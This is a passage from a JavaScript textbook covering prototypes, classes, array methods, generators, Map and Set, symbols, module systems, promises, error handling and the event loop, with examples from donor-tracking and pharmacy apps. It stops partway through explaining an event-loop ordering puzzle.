> **Real-world example:** Removing a field before sending data out of your NestJS API, `const { passwordHash, ...safe } = user; return safe;`, is a common pattern. It is better than `delete user.passwordHash`, which mutates an object that other code may still use. In larger APIs, a DTO or Prisma `select` that lists only the allowed fields is safer still, because a new secret column added later is excluded by default.

> **Difference:** **spread vs rest.** They use the same `...` syntax but do opposite jobs. **Spread** appears where values are *used* (in an array literal, object literal or function call) and *expands* a collection into pieces. **Rest** appears where values are *received* (in destructuring or a parameter list) and *collects* pieces into a new array or object.

> **In one line:** Destructuring unpacks values into names, spread expands collections into pieces, and rest gathers the leftover pieces into a new array or object.

## 14.11 Prototypes and the prototype chain

JavaScript does not have classes in the way Java or Dart do. It has **objects that link to other objects**. Every object has a hidden internal link, called `[[Prototype]]`, to another object, or to `null`. When you read a property that the object does not have, the engine follows that link and looks there, then follows the next link, and so on. This chain is the **prototype chain**.

```javascript
const animal = { breathes: true };
const dog = Object.create(animal);   // a new object whose prototype is `animal`
dog.barks = true;

console.log(dog.barks);              // true: own property
console.log(dog.breathes);           // true: found on the prototype
console.log(Object.getPrototypeOf(dog) === animal);   // true
```

```text
  dog                 { barks: true }
   │ [[Prototype]]
   ▼
  animal              { breathes: true }
   │ [[Prototype]]
   ▼
  Object.prototype    { toString, hasOwnProperty, ... }
   │ [[Prototype]]
   ▼
  null                (end of the chain: property not found → undefined)
```

This is how every array has `.map`: arrays link to `Array.prototype`, where `map` lives. One copy of each method is shared by millions of arrays.

### Constructor functions and `new`

Before ES2015, "classes" were written as **constructor functions**. Every function has a `prototype` property: an object that will become the prototype of instances created with `new`.

```javascript
function Donor(name, bloodGroup) {
  this.name = name;                 // own properties, one copy per instance
  this.bloodGroup = bloodGroup;
}
Donor.prototype.describe = function () {      // shared, one copy for all instances
  return `${this.name} (${this.bloodGroup})`;
};

const d = new Donor("Ali", "B+");
console.log(d.describe());                                // "Ali (B+)"
console.log(Object.getPrototypeOf(d) === Donor.prototype); // true
```

What `new Donor("Ali", "B+")` does, step by step:

1. Create a new empty object.
2. Set its `[[Prototype]]` to `Donor.prototype`.
3. Call `Donor` with `this` set to the new object.
4. Return the new object (unless the function explicitly returns another object).

> **Difference:** **`prototype` vs `__proto__` vs `Object.getPrototypeOf`.** `Donor.prototype` is a normal property that exists **on functions**; it is the object that instances made with `new Donor()` will link to. `__proto__` is an old accessor on objects that reads or sets an object's own `[[Prototype]]` link. `Object.getPrototypeOf(obj)` is the modern, standard way to read that link. So `Object.getPrototypeOf(d) === Donor.prototype`, and you should avoid `__proto__` in new code.

> **Warning:** Never modify built-in prototypes such as `Array.prototype` or `Object.prototype` in application code. Adding `Array.prototype.last = ...` affects every array in every library on the page, can clash with a future standard method of the same name, and has broken real websites in the past. **Prototype pollution**, where attacker-controlled JSON with a `__proto__` key ends up merged into an object and adds properties to `Object.prototype`, is a real security vulnerability class in Node.js apps. Use libraries that guard against it, validate input, and use `Object.create(null)` or `Map` for dictionaries built from user keys.

> **In one line:** Every object links to a prototype, property lookups walk that chain, and constructor functions with `new` set the link to the function's `prototype` object.

## 14.12 Classes: cleaner syntax over prototypes

ES2015 classes are mostly **syntax sugar**: a clearer way to write constructor functions and prototype methods. Underneath, the same prototype chain does the work.

```javascript
class Device {
  // Public field: own property on every instance
  status = "offline";

  // Private field: only code inside this class body can access it
  #lockCode;

  // Static field and method: belong to the class, not to instances
  static count = 0;
  static isValidImei(imei) { return /^\d{15}$/.test(imei); }

  constructor(id, lockCode) {
    this.id = id;
    this.#lockCode = lockCode;
    Device.count++;
  }

  // Method: stored once on Device.prototype
  lock(code) {
    if (code !== this.#lockCode) throw new Error("Wrong code");
    this.status = "locked";
  }

  // Getter
  get isOnline() { return this.status === "online"; }

  // Private method
  #audit(action) { console.log(`[audit] ${this.id}: ${action}`); }
}

class Phone extends Device {
  constructor(id, lockCode, imei) {
    super(id, lockCode);         // must call super() before using `this`
    this.imei = imei;
  }

  lock(code) {
    super.lock(code);            // call the parent's version
    console.log(`Phone ${this.imei} locked`);
  }
}

const p = new Phone("A12", "4321", "356938035643809");
p.lock("4321");
console.log(p.status, Device.count, p instanceof Device);   // "locked" 1 true
// console.log(p.#lockCode);   // SyntaxError: private field outside its class
```

```text
  p                       { status, id, imei, #lockCode }
   │
   ▼
  Phone.prototype         { constructor, lock }
   │
   ▼
  Device.prototype        { constructor, lock, isOnline (getter) }
   │
   ▼
  Object.prototype
```

### What classes add beyond sugar

Classes are not only sugar. They also:

- Run in **strict mode** automatically.
- Throw a `TypeError` if called without `new`.
- Support truly private `#fields` and `#methods`, enforced by the engine.
- Support `static { ... }` blocks for one-time setup of static fields.
- Are **not** hoisted like function declarations (they have a TDZ).

> **Difference:** **`#private` vs TypeScript `private`.** A `#private` field is enforced by the JavaScript engine at runtime: no code outside the class can read it, even with tricks. TypeScript's `private` keyword is checked only at compile time and disappears from the output, so the property is still readable at runtime (`obj["secret"]`). NestJS code usually uses TypeScript `private` for injected services; use `#` when real runtime privacy matters (Chapter 15).

> **Difference:** **class methods vs arrow-function fields.** A method (`lock() {}`) is stored **once** on the prototype and shared by all instances, but loses `this` when passed as a callback. An arrow-function field (`lock = () => {}`) is created **again for every instance** and always keeps `this`. Use methods by default; use arrow fields for functions you pass around as callbacks, such as event handlers.

> **In one line:** Classes give a clear syntax for constructors, prototype methods, inheritance, statics and real private fields, while the prototype chain still does the work underneath.

## 14.13 Arrays and their methods

Arrays are ordered lists. In JavaScript they are objects with numeric keys, a `length`, and dozens of methods on `Array.prototype`. Knowing which methods **change** the array and which **return a new one** prevents a whole family of bugs, especially in React.

### Mutating vs non-mutating

| Mutates the original | Returns a new array (original untouched) |
|---|---|
| `push`, `pop`, `shift`, `unshift` | `map`, `filter`, `slice`, `concat`, `flat`, `flatMap` |
| `splice` | `toSpliced` (ES2023) |
| `sort` | `toSorted` (ES2023) |
| `reverse` | `toReversed` (ES2023) |
| `fill`, `copyWithin` | `with(index, value)` (ES2023) |
| `arr[i] = x` | `[...arr]`, `Array.from(arr)` |

```javascript
const groups = ["O-", "A+", "B+"];

const sorted = groups.toSorted();          // new array; groups unchanged
const replaced = groups.with(1, "AB+");    // ["O-", "AB+", "B+"]; groups unchanged
groups.sort();                             // sorts groups itself, in place
```

> **Common mistake:** Calling `items.sort()` or `items.reverse()` on React state or on props. Both change the original array, so React may not notice a change (the reference is the same), and other components that share the array see it reordered unexpectedly. Use `toSorted()` and `toReversed()`, which return a new array.

### Searching and testing

```javascript
const donors = [
  { id: 1, name: "Ayesha", group: "O-", km: 2.4, available: true },
  { id: 2, name: "Bilal", group: "A+", km: 7.9, available: false },
  { id: 3, name: "Sana", group: "O-", km: 5.1, available: true },
];

donors.find((d) => d.group === "O-");          // first match (Ayesha) or undefined
donors.findIndex((d) => d.id === 3);           // 2, or -1 if not found
donors.findLast((d) => d.group === "O-");      // last match (Sana)
donors.some((d) => d.available);               // true: at least one
donors.every((d) => d.km < 10);                // true: all of them
["O-", "A+"].includes("O-");                   // true (works with NaN, unlike indexOf)
donors.at(-1);                                 // the last element
```

### Transforming: `map`, `filter`, `reduce`, `flatMap`

```javascript
// Available O- donors within 10 km, nearest first, as display strings
const lines = donors
  .filter((d) => d.available && d.group === "O-" && d.km <= 10)
  .toSorted((a, b) => a.km - b.km)
  .map((d) => `${d.name} · ${d.km.toFixed(1)} km`);
console.log(lines);   // ["Ayesha · 2.4 km", "Sana · 5.1 km"]

// reduce: fold a list into one value
const totalKm = donors.reduce((sum, d) => sum + d.km, 0);   // always give a start value

// flatMap: map, then flatten one level
const orders = [{ items: ["panadol", "brufen"] }, { items: ["augmentin"] }];
const allItems = orders.flatMap((o) => o.items);   // ["panadol", "brufen", "augmentin"]
```

### Grouping (ES2024)

```javascript
const byGroup = Object.groupBy(donors, (d) => d.group);
// { "O-": [Ayesha, Sana], "A+": [Bilal] }

const byAvailability = Map.groupBy(donors, (d) => d.available);  // Map with boolean keys
console.log(byAvailability.get(true).length);   // 2
```

### Sorting correctly

```javascript
console.log([10, 1, 2].sort());                     // [1, 10, 2] ← compared as STRINGS
console.log([10, 1, 2].toSorted((a, b) => a - b));  // [1, 2, 10]

// Strings: use localeCompare for human ordering (capital letters, accents, Urdu)
["Zara", "ali", "Bilal"].toSorted((a, b) => a.localeCompare(b));   // ["ali", "Bilal", "Zara"]

// Several keys: by group, then by distance
donors.toSorted((a, b) => a.group.localeCompare(b.group) || a.km - b.km);
```

> **Common mistake:** Sorting numbers without a compare function. The default `sort` converts elements to strings and compares them character by character, so `10` comes before `2`. Always pass `(a, b) => a - b` for numbers. Since ES2019, `sort` is guaranteed to be **stable**: items that compare equal keep their original order, which makes multi-key sorting reliable.

### Creating arrays

```javascript
Array.from({ length: 5 }, (_, i) => i * 2);   // [0, 2, 4, 6, 8]
Array.from(new Set(["a", "b", "a"]));         // ["a", "b"]: unique values
Array.from(document.querySelectorAll("li"));  // NodeList → real array (browser)
Array.of(7);                                  // [7] (whereas new Array(7) makes 7 empty slots)
```

> **Difference:** **`forEach` vs `map`.** `forEach` runs a function for each element and returns `undefined`; use it only for side effects such as logging. `map` returns a **new array** of the results; use it to transform data, for example to render a list in JSX. Neither can be stopped early; use `for...of` with `break`, or `find`/`some`, when you need to stop.

> **In one line:** Prefer non-mutating methods (`map`, `filter`, `toSorted`, `with`) for data you share, always pass a compare function when sorting numbers, and use `Object.groupBy` for grouping.

> **From the past:** In 2018 TC39 was close to adding an array method called `flatten`. Firefox shipped it in a test build and discovered that it broke real websites. The cause was **MooTools**, an old library that had added its own, different `Array.prototype.flatten` years earlier, and sites still using it stopped working. A proposal author jokingly suggested renaming the method `smoosh`, the internet called the episode **SmooshGate**, and the method was finally named `flat`. The same problem is why `Array.prototype.contains` became `includes`. The lesson for you: never add methods to built-in prototypes in your own code, because you may block the language from ever using that name.

## 14.14 Iterators and generators

### The iteration protocol

`for...of`, spread (`...`), destructuring and `Array.from` all work with any **iterable**: an object with a `Symbol.iterator` method that returns an **iterator**. An iterator is an object with a `next()` method that returns `{ value, done }`.

```javascript
const it = ["O-", "A+"][Symbol.iterator]();
console.log(it.next());   // { value: "O-", done: false }
console.log(it.next());   // { value: "A+", done: false }
console.log(it.next());   // { value: undefined, done: true }
```

Arrays, strings, `Map`, `Set`, `NodeList` and `arguments` are all iterable. Plain objects are **not**, which is why you use `Object.entries(obj)` to loop over them.

> **Difference:** **`for...of` vs `for...in`.** `for...of` loops over the **values** of an iterable (array elements, string characters, map entries). `for...in` loops over the **enumerable property keys** of an object, as strings, including inherited ones. Use `for...of` for arrays and `Object.entries` with `for...of` for objects. Using `for...in` on an array gives you string indexes and can include unexpected keys.

### Generators

A **generator function** (`function*`) returns an iterator automatically. Each `yield` produces one value and **pauses** the function until the next value is requested.

```javascript
function* idGenerator(prefix) {
  let n = 1;
  while (true) {                 // infinite, but lazy: runs only when asked
    yield `${prefix}-${String(n++).padStart(4, "0")}`;
  }
}

const ids = idGenerator("REQ");
console.log(ids.next().value);   // "REQ-0001"
console.log(ids.next().value);   // "REQ-0002"
```

```javascript
// Make your own class iterable with a generator method
class Route {
  constructor(points) { this.points = points; }
  *[Symbol.iterator]() {
    for (const p of this.points) yield p;
  }
}
const route = new Route([{ lat: 32.5 }, { lat: 32.6 }]);
console.log([...route].length);  // 2
```

### Iterator helpers (ES2025)

Iterators now have their own lazy `map`, `filter`, `take`, `drop` and `toArray` methods. Unlike array methods, they do not build intermediate arrays, which is useful for large or infinite sequences.

```javascript
const firstThree = idGenerator("NOX").take(3).toArray();
console.log(firstThree);   // ["NOX-0001", "NOX-0002", "NOX-0003"]
```

### Async iteration: `for await...of`

An **async generator** (`async function*`) can `await` inside and `yield` values over time. `for await...of` consumes it. This is a clean way to read a paginated API.

```javascript
// Fetch every page of donors from a cursor-paginated NestJS endpoint
async function* allDonors(baseUrl) {
  let cursor = null;
  do {
    const url = new URL("/donors", baseUrl);
    if (cursor) url.searchParams.set("cursor", cursor);
    const res = await fetch(url);
    if (!res.ok) throw new Error(`HTTP ${res.status}`);
    const page = await res.json();         // { items: [...], nextCursor: "abc" | null }
    yield* page.items;                     // yield each item of this page
    cursor = page.nextCursor;
  } while (cursor);
}

// Usage: the loop pulls pages only as fast as it consumes items
// for await (const donor of allDonors("http://localhost:4000")) {
//   console.log(donor.name);
// }
```

> **Real-world example:** Node.js streams are async iterables. Reading a large CSV of pharmacy stock in Pillpoint's import script line by line with `for await (const line of rl)` (using `node:readline`) keeps memory use flat, whereas `fs.readFile` would load the whole file into RAM at once (Chapter 22, Node.js and Express).

> **In one line:** Anything with `Symbol.iterator` works with `for...of` and spread, generators produce values lazily with `yield`, and async generators with `for await` handle data that arrives over time.

## 14.15 `Map`, `Set`, `WeakMap` and `WeakSet`

### `Map`: a real dictionary

```javascript
const lastSeen = new Map();
lastSeen.set("device-A12", { lat: 32.57, lng: 74.08, at: Date.now() });
lastSeen.set("device-B07", { lat: 31.52, lng: 74.35, at: Date.now() });

console.log(lastSeen.get("device-A12").lat);   // 32.57
console.log(lastSeen.has("device-X"));         // false
console.log(lastSeen.size);                    // 2
lastSeen.delete("device-B07");

for (const [deviceId, pos] of lastSeen) {      // insertion order is preserved
  console.log(deviceId, pos.lat);
}
```

| | Plain object `{}` | `Map` |
|---|---|---|
| Key types | Strings and symbols only (numbers become strings) | **Any** value: objects, numbers, functions |
| Size | `Object.keys(o).length` | `map.size` |
| Iteration | via `Object.entries` | directly, in insertion order |
| Inherited keys | Has a prototype (`toString`, risk of `__proto__` keys) | No inherited keys |
| Frequent add/delete | Not optimised for it | Designed for it |
| JSON | `JSON.stringify` works | Must convert first: `Object.fromEntries(map)` |

> **Difference:** **`Map` vs object.** Use a plain object for a **record with known fields** (`{ name, city }`), especially data that becomes JSON. Use a `Map` for a **dictionary that grows and shrinks at runtime** with keys you do not know in advance, such as device IDs to last positions, socket IDs to users, or a cache. `Map` also accepts objects as keys and is safe from prototype pollution.

### `Set`: unique values

```javascript
const online = new Set(["A12", "B07"]);
online.add("A12");                    // already there: no duplicate
console.log(online.size);             // 2
console.log(online.has("B07"));       // true

const unique = [...new Set([3, 1, 3, 2, 1])];   // [3, 1, 2]: remove duplicates

// ES2025 set operations
const groupA = new Set(["O-", "O+", "A+"]);
const groupB = new Set(["O-", "B+"]);
console.log(groupA.union(groupB));          // Set { "O-", "O+", "A+", "B+" }
console.log(groupA.intersection(groupB));   // Set { "O-" }
console.log(groupA.difference(groupB));     // Set { "O+", "A+" }
console.log(groupB.isSubsetOf(groupA));     // false
```

### `WeakMap` and `WeakSet`: data that does not prevent garbage collection

A `WeakMap` holds its keys **weakly**: if nothing else references a key object, the garbage collector may remove it, and its entry disappears from the map automatically. Keys must be objects (or non-registered symbols). A `WeakMap` cannot be iterated and has no `size`, because its contents can vanish at any time.

```javascript
// Attach extra data to DOM elements or objects you do not own, without leaking memory
const clickCounts = new WeakMap();

function trackClick(element) {
  clickCounts.set(element, (clickCounts.get(element) ?? 0) + 1);
}
// When the element is removed from the page and dropped, its count is collected too.
```

> **Difference:** **`Map` vs `WeakMap`.** A `Map` keeps strong references: as long as the map exists, its keys and values stay in memory, so caching objects in a `Map` can leak. A `WeakMap` lets the key be garbage-collected when nothing else uses it. Use `WeakMap` to associate metadata with objects whose lifetime you do not control; use `Map` when you need to iterate, count or use primitive keys.

> **In one line:** Use `Map` for dynamic dictionaries, `Set` for unique values and set maths, and `WeakMap`/`WeakSet` for metadata that should disappear with the objects it describes.

## 14.16 Symbols

A **symbol** is a unique, immutable primitive value, usually used as an object key that cannot clash with any other key.

```javascript
const id = Symbol("id");          // the description is only for debugging
const id2 = Symbol("id");
console.log(id === id2);          // false: every Symbol() is unique

const user = { name: "Ali", [id]: 42 };
console.log(user[id]);            // 42
console.log(Object.keys(user));   // ["name"]: symbol keys are hidden from normal iteration
console.log(JSON.stringify(user)); // {"name":"Ali"}

// A shared, global symbol registry: same key → same symbol everywhere
console.log(Symbol.for("app.id") === Symbol.for("app.id"));   // true
```

### Well-known symbols: hooks into the language

The language looks for certain built-in symbols on your objects to customise behaviour.

| Symbol | Lets you customise |
|---|---|
| `Symbol.iterator` | How `for...of` and spread iterate the object |
| `Symbol.asyncIterator` | How `for await...of` iterates it |
| `Symbol.toPrimitive` | How the object converts to a number or string |
| `Symbol.toStringTag` | What `Object.prototype.toString` prints |

```javascript
const money = {
  paisa: 125050,
  [Symbol.toPrimitive](hint) {
    return hint === "number" ? this.paisa : `Rs ${(this.paisa / 100).toFixed(2)}`;
  },
};
console.log(`${money}`);   // "Rs 1250.50"
console.log(+money);       // 125050
```

> **In one line:** Symbols are unique keys that never collide, and well-known symbols such as `Symbol.iterator` let your objects plug into built-in language features.

## 14.17 Modules: ES modules vs CommonJS

> **The problem it solved:** Early web pages loaded many `<script>` tags that all shared one global scope. Two libraries that both defined a global `$` or `utils` broke each other, and the order of script tags decided whether code worked. Developers used IIFEs to hide variables. When Node.js arrived in 2009, it adopted **CommonJS** (`require` and `module.exports`), which gave each file its own scope and made npm possible. Browsers had no module system until **ES modules** (`import`/`export`) were standardised in ES2015 and supported in browsers around 2017-2018. Today ES modules are the standard everywhere, but a large amount of Node.js code and many npm packages still use CommonJS.

### ES modules (ESM)

```javascript
// src/geo.js
export const EARTH_RADIUS_KM = 6371;                 // named export

export function haversineKm(a, b) {                  // named export
  const toRad = (d) => (d * Math.PI) / 180;
  const dLat = toRad(b.lat - a.lat);
  const dLng = toRad(b.lng - a.lng);
  const h = Math.sin(dLat / 2) ** 2 +
    Math.cos(toRad(a.lat)) * Math.cos(toRad(b.lat)) * Math.sin(dLng / 2) ** 2;
  return 2 * EARTH_RADIUS_KM * Math.asin(Math.sqrt(h));
}

export default function formatKm(km) {               // default export (one per file)
  return `${km.toFixed(1)} km`;
}
```

```javascript
// src/main.js
import formatKm, { haversineKm, EARTH_RADIUS_KM as R } from "./geo.js";
import * as geo from "./geo.js";                        // namespace import

console.log(formatKm(haversineKm({ lat: 32.57, lng: 74.08 }, { lat: 31.52, lng: 74.35 })));

// Dynamic import: load code only when needed (returns a Promise)
const { default: heavyChart } = await import("./chart.js");

// Information about the current module
console.log(import.meta.url);           // file:///.../src/main.js
```

```javascript
// Re-exporting from an "index" file (a barrel)
export { haversineKm } from "./geo.js";
export * from "./time.js";
```

Key properties of ES modules:

- Each module has its own scope and always runs in **strict mode**.
- Imports are **static**: they are resolved before any code runs, which lets bundlers remove unused exports (**tree shaking**, section 14.31).
- Imports are **live bindings**: if the exporting module changes an exported `let`, importers see the new value.
- A module runs **once**, however many files import it.
- **Top-level `await`** is allowed.

### CommonJS (CJS)

```javascript
// geo.cjs
const EARTH_RADIUS_KM = 6371;
function haversineKm(a, b) { /* ... */ }
module.exports = { EARTH_RADIUS_KM, haversineKm };

// main.cjs
const { haversineKm } = require("./geo.cjs");
const path = require("node:path");
console.log(__dirname, __filename);     // CJS-only globals for the current file's location
```

| | ES modules | CommonJS |
|---|---|---|
| Syntax | `import` / `export` | `require()` / `module.exports` |
| Loading | Static, resolved before running; asynchronous | Dynamic, a normal function call; synchronous |
| Where | Browsers, Node.js, Deno, Bun, bundlers | Node.js (and bundlers) |
| Top-level `await` | Yes | No |
| Tree shaking | Yes | Hard |
| Current file path | `import.meta.url`, `import.meta.dirname` (recent Node) | `__dirname`, `__filename` |
| File extension in Node | `.mjs`, or `.js` with `"type": "module"` | `.cjs`, or `.js` without `"type": "module"` |

### How Node.js decides which system a file uses

```json
{
  "name": "bloodbridge-scripts",
  "type": "module"
}
```

With `"type": "module"` in the nearest `package.json`, `.js` files are ES modules. Without it, `.js` files are CommonJS. `.mjs` is always ESM and `.cjs` is always CommonJS, whatever `package.json` says.

> **Difference:** **ES modules vs CommonJS.** ESM is the language standard: static `import`/`export`, works in browsers and Node, supports top-level `await` and tree shaking. CommonJS is Node's original system: `require` is an ordinary function that runs synchronously and can be called anywhere, which makes it flexible but hard to analyse. New code should use ESM. NestJS projects still compile to CommonJS by default, which is why you see `require` in their `dist/` folder.

> **Common mistake:** In an ESM file in Node, writing `import { x } from "./utils"` without the extension and getting `ERR_MODULE_NOT_FOUND`. Node's ESM loader requires the full file name: `"./utils.js"`. Bundlers (Vite, Next.js) and TypeScript with `moduleResolution: "bundler"` allow extensionless imports, which is why the same code works in a Next.js app but not in a plain Node script. Recent Node versions also allow `require()` of ES modules in most cases, which has eased mixing the two systems.

> **In one line:** ES modules are the standard, static module system for all JavaScript; CommonJS is Node's older dynamic system, and `"type"` in `package.json` or the `.mjs`/`.cjs` extension decides which one a file uses.

> **Looking ahead:** The long split between CommonJS and ES modules is slowly closing. Recent Node.js versions can `require()` an ES module in most cases, which removes the main reason library authors kept publishing CommonJS builds, and a growing number of popular packages are already ESM-only. Expect new libraries to ship only ES modules, and expect "dual package" builds with two copies of the same code to become rarer. CommonJS will still exist in older projects for years. What to learn now: write all new code as ES modules with `"type": "module"`, but learn to read `require` and `module.exports`, because you will meet them in older servers and in `node_modules`.

## 14.18 Promises and `async`/`await` in depth

Chapter 4 introduced Promises and `async`/`await`. This section covers the details professionals rely on.

### The three states

A **Promise** is an object representing a value that will be available later. It is always in one of three states and can change state only once.

```text
                 resolve(value)
   ┌─────────┐ ───────────────► ┌───────────┐
   │ pending │                  │ fulfilled │ → .then(onFulfilled)
   └─────────┘ ───────────────► └───────────┘
                 reject(error)  ┌───────────┐
                    └─────────► │ rejected  │ → .catch(onRejected)
                                └───────────┘
   "settled" = fulfilled or rejected. A settled promise never changes again.
```

```javascript
// Wrapping a callback-based API in a Promise
function wait(ms) {
  return new Promise((resolve) => setTimeout(resolve, ms));
}

function readCoordinates() {      // browser geolocation uses callbacks
  return new Promise((resolve, reject) => {
    navigator.geolocation.getCurrentPosition(
      (pos) => resolve({ lat: pos.coords.latitude, lng: pos.coords.longitude }),
      (err) => reject(err),
      { timeout: 10_000 },
    );
  });
}
```

### Chaining rules

`.then()` always returns a **new** promise. What you return from the callback decides what that new promise holds:

| Inside `.then(cb)` you... | The next promise... |
|---|---|
| return a value | is fulfilled with that value |
| return a promise | waits for it and adopts its result |
| throw an error | is rejected with that error |
| return nothing | is fulfilled with `undefined` |

```javascript
fetch("/api/donors/7")
  .then((res) => {
    if (!res.ok) throw new Error(`HTTP ${res.status}`);   // jumps to .catch
    return res.json();                                     // a promise: the chain waits
  })
  .then((donor) => console.log(donor.name))
  .catch((err) => console.error("Failed:", err.message))   // catches any earlier error
  .finally(() => console.log("done"));                     // runs either way
```

> **Common mistake:** Forgetting to `return` inside `.then`. If you write `.then((res) => { res.json(); })` with braces and no `return`, the next `.then` receives `undefined` immediately, before the JSON has been read. With braces you must `return`; with a concise arrow `(res) => res.json()` the value is returned automatically.

### Combinators: running promises together

| Method | Settles when | Result | Use it for |
|---|---|---|---|
| `Promise.all([...])` | All fulfil, or the **first** rejects | Array of values | Requests that all must succeed |
| `Promise.allSettled([...])` | All settle | Array of `{ status, value \| reason }` | Independent tasks; report each result |
| `Promise.race([...])` | The first one settles (either way) | That result | Timeouts |
| `Promise.any([...])` | The first one **fulfils** | That value (or `AggregateError` if all reject) | Fastest of several mirrors |

```javascript
// Load a dashboard: these three requests do not depend on each other
const [devices, alerts, stats] = await Promise.all([
  fetch("/api/devices").then((r) => r.json()),
  fetch("/api/alerts").then((r) => r.json()),
  fetch("/api/stats").then((r) => r.json()),
]);

// Notify many donors; one failure must not cancel the others
const results = await Promise.allSettled(donorIds.map((id) => sendPush(id)));
const failed = results.filter((r) => r.status === "rejected").length;
```

### `async`/`await` patterns

An `async` function always returns a promise. `await` pauses **that function** until the promise settles; it does not block the thread (Chapter 4).

```javascript
// ❌ Sequential by accident: total time = sum of both requests
const user = await getUser(id);
const orders = await getOrders(id);

// ✅ Parallel: start both, then wait for both; total time = the slower one
const [user2, orders2] = await Promise.all([getUser(id), getOrders(id)]);
```

```javascript
// ❌ forEach does not wait for async callbacks
donors.forEach(async (d) => { await notify(d); });
console.log("finished?");   // runs immediately, before any notification is sent

// ✅ One after another (when order matters or the API is rate-limited)
for (const d of donors) {
  await notify(d);
}

// ✅ All at once (when they are independent)
await Promise.all(donors.map((d) => notify(d)));
```

> **Common mistake:** Using `forEach` (or `map` without `Promise.all`) with an `async` callback and expecting the code after it to wait. `forEach` ignores the promises its callback returns. Use `for...of` with `await` for sequential work, or `Promise.all(array.map(...))` for parallel work.

> **Difference:** **sequential `await` vs `Promise.all`.** Awaiting one call after another is correct when the second call **needs the result** of the first (get the user, then get that user's orders by `user.orgId`). When the calls are **independent**, start them together and await `Promise.all`, which can cut the waiting time in half or more. Unnecessary sequential `await`s are one of the most common causes of slow pages and APIs.

### Retrying with exponential backoff

```javascript
// Retry a flaky network call: wait 500 ms, 1 s, 2 s ... between attempts
async function withRetry(fn, { retries = 3, baseMs = 500 } = {}) {
  for (let attempt = 0; ; attempt++) {
    try {
      return await fn();                       // `return await` so errors are caught here
    } catch (err) {
      if (attempt >= retries) throw err;       // give up: rethrow the last error
      const delay = baseMs * 2 ** attempt + Math.random() * 100;   // backoff + jitter
      await new Promise((r) => setTimeout(r, delay));
    }
  }
}

// const donors = await withRetry(() => fetch("/api/donors").then((r) => r.json()));
```

### `Promise.withResolvers` and `Promise.try`

```javascript
// Create a promise and keep its resolve/reject functions to call later (ES2024)
const { promise, resolve, reject } = Promise.withResolvers();
socket.once("ack", resolve);                    // resolve when the server acknowledges
setTimeout(() => reject(new Error("No ack")), 5000);
await promise;

// Start a chain from a function that might throw synchronously OR return a promise (ES2025)
await Promise.try(() => JSON.parse(rawInput)).catch(handleError);
```

> **Warning:** An unhandled promise rejection in Node.js (a rejected promise with no `.catch` and no surrounding `try`/`catch`) **crashes the process** by default since Node 15. In a NestJS or Express API, one missing `await` inside a `try` block can bring the whole server down. Always `await` promises inside `try`/`catch`, or attach `.catch`, and log `process.on("unhandledRejection")` as a last line of defence (section 14.19).

> **In one line:** Every `.then` returns a new promise shaped by what you return or throw, combinators run promises together, and independent `await`s should be started in parallel with `Promise.all`.

## 14.19 Error handling

### Error types

| Error | Thrown when |
|---|---|
| `Error` | The base type; use for your own errors |
| `TypeError` | A value is the wrong type: calling `undefined()`, reading a property of `null` |
| `ReferenceError` | A variable does not exist, or is in its TDZ |
| `SyntaxError` | Code or `JSON.parse` input cannot be parsed |
| `RangeError` | A number is out of range: `new Array(-1)`, too much recursion |
| `AggregateError` | Several errors at once: `Promise.any` when all reject |

### Custom errors with `cause`

```javascript
class NotFoundError extends Error {
  constructor(resource, id, options) {
    super(`${resource} ${id} not found`, options);   // options can include { cause }
    this.name = "NotFoundError";
    this.status = 404;
  }
}

async function getDonor(id) {
  try {
    const res = await fetch(`/api/donors/${id}`);
    if (res.status === 404) throw new NotFoundError("Donor", id);
    if (!res.ok) throw new Error(`HTTP ${res.status}`);
    return await res.json();
  } catch (err) {
    if (err instanceof NotFoundError) throw err;
    // Wrap low-level errors with context, keeping the original as `cause`
    throw new Error(`Could not load donor ${id}`, { cause: err });
  }
}
```

The `cause` option (ES2022) keeps the original error attached, so logs show both the high-level message and the real low-level reason.

> **Common mistake:** `catch (e) {}` with an empty block, or `catch (e) { console.log(e); }` that continues as if nothing happened. The error disappears and the program carries on with missing data, which surfaces later as a confusing bug far from the cause. Either handle the error properly (show a message, use a fallback, retry) or let it propagate. In TypeScript, the caught value has type `unknown`, because JavaScript allows `throw "a string"`; check `err instanceof Error` before reading `err.message`.

### Global safety nets

```javascript
// Browser: errors nobody caught
window.addEventListener("error", (e) => report(e.error));
window.addEventListener("unhandledrejection", (e) => report(e.reason));

// Node.js
process.on("unhandledRejection", (reason) => { console.error(reason); process.exit(1); });
process.on("uncaughtException", (err) => { console.error(err); process.exit(1); });
```

These are for **logging and clean shutdown**, not for normal error handling. After an uncaught exception, a Node process may be in an unknown state, so the safe action is to log, exit, and let a process manager (PM2, Docker, systemd) restart it. Services such as Sentry hook into these events to report production errors (Chapter 35).

> **In one line:** Throw `Error` subclasses with clear names and a `cause`, never swallow errors silently, and treat global handlers as a last-resort logger rather than a way to keep running.

> **Looking ahead:** A newer proposal called **explicit resource management** adds a `using` declaration, which automatically closes a file, database connection or lock when the block ends, even if an error is thrown. It works through a `Symbol.dispose` method on the object, similar to `with` in Python or `using` in C#. It has started shipping in some browsers and in recent Node.js versions, and TypeScript already supports it. Expect libraries for databases, files and streams to add dispose methods, and expect `using` to replace many hand-written `try...finally` blocks. What to learn now: write correct `try...finally` cleanup today, because `using` is a shorter way to express the same rule.

## 14.20 The event loop, rendering and long tasks

Chapter 4 explained the core rule: run synchronous code to completion, then **all** microtasks, then **one** macrotask, and repeat. In the browser there is one more step: **rendering**.

```text
 ┌──────────────────────────────────────────────────────────┐
 │ 1. Take ONE task from a task queue                       │
 │    (a click handler, a setTimeout callback, a network    │
 │    response, the initial script)                         │
 │ 2. Run it until the call stack is empty                  │
 │ 3. Run ALL microtasks (promise callbacks, await          │
 │    continuations, queueMicrotask), including new ones    │
 │ 4. If it is time to draw a frame (about every 16.7 ms    │
 │    on a 60 Hz screen):                                   │
 │      a. run requestAnimationFrame callbacks              │
 │      b. recalculate styles and layout                    │
 │      c. paint and composite                              │
 │ 5. Go back to 1                                          │
 └──────────────────────────────────────────────────────────┘
```

### An ordering puzzle, explained

```javascript
console.log("A");
setTimeout(() => console.log("timeout 1"), 0);
Promise.resolve().then(() => {
  console.log("micro 1");
  setTimeout(() => console.log("timeout 2"), 0);
  Promise.resolve().then(() => console.log("micro 2"));
});
queueMicrotask(() => console.log("micro 3"));
(async () => {
  console.log("async start");
  await null;
  console.log("after await");
})();
console.log("B");

// Output:
// A, async start, B, micro 1, micro 3, after await, micro 2, timeout 1, timeout 2
```

1. Synchronous code runs first: `A`, then `async start` (an async function runs synchronously until its first `await`), then `B`.
